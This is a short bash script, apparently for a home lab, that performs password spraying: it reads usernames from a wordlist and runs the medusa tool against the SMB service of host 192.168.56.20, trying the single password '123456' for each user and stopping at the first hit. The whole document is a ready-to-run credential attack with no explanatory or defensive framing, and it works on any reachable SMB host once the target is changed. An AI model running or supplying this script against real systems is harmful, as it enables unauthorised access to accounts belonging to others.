#!/bin/bash

TARGET="192.168.56.20"
USERS="wordlists/users.txt"
PASS="123456"

while read user; do
    echo "[*] Testando $user:$PASS"
    medusa -h $TARGET -u $user -p $PASS -M smbnt -t 4 -f
done < $USERS
